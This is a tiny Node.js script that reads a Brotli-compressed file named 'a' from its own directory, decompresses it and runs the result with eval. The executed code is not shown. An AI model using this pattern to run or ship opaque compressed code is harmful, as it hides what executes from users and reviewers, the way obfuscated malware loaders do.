import*as fs from"node:fs"
import{brotliDecompressSync as b}from"node:zlib"
eval(b(fs.readFileSync(import.meta.dirname+'/a'))+'')
